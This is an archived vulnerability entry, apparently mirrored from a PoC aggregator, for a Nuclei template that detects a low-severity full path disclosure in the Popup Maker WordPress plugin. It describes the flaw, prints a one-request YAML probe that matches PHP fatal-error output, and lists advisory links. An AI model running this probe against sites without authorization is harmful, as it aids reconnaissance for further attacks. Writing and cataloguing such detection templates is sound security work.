---
title: 'wp-popup-maker-fpd: Popup Maker - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Popup Maker
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-popup-maker-fpd.yaml
biupoc_url: https://poc.biu.life/ti/AU1X54i5d9r68iPTnkT9bs2Rp9NydafSSNbGxd_zKkv1cZqJiM78vgrBYOuGqalH6lWXZNJxuyKHea2tdwrFKJ420i4eBC6dZg
references:
- https://pentest-tools.com/vulnerabilities-exploits/popup-maker-full-path-disclosure_28521
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-popup-maker-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/c15c942ee0e75c802f859833240f62ce0ef4d3d6
- https://wpscan.com/vulnerability/6d7a2793-1eb3-4928-8120-36a8744fa7e4/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-popups-lite/wp-popups-wordpress-popup-builder-2201-unauthenticated-full-path-disclosure
---

# wp-popup-maker-fpd: Popup Maker - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AU1X54i5d9r68iPTnkT9bs2Rp9NydafSSNbGxd_zKkv1cZqJiM78vgrBYOuGqalH6lWXZNJxuyKHea2tdwrFKJ420i4eBC6dZg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Popup Maker
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Popup Maker WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-popup-maker-fpd

info:
  name: Popup Maker - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    Popup Maker WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/popup-maker/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/popup-maker/"
  tags: debug,wordpress,wp,wp-plugin,popup-maker,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/popup-maker/classes/Activator.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "undefined function", "popup-maker")'
        condition: and
# digest: 4a0a004730450220756383f601e2f35ef1b8c66c9479e536416866c923cf5fd2526dc2d01f104613022100eda1a160b15a95452c9421663c82a0a051125a759b543007d42da1d96a5574d4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-popup-maker-fpd-popup-maker-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-popup-maker-fpd-popup-maker-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-popup-maker-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/popup-maker-full-path-disclosure_28521
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-popup-maker-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/c15c942ee0e75c802f859833240f62ce0ef4d3d6
- https://wpscan.com/vulnerability/6d7a2793-1eb3-4928-8120-36a8744fa7e4/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-popups-lite/wp-popups-wordpress-popup-builder-2201-unauthenticated-full-path-disclosure
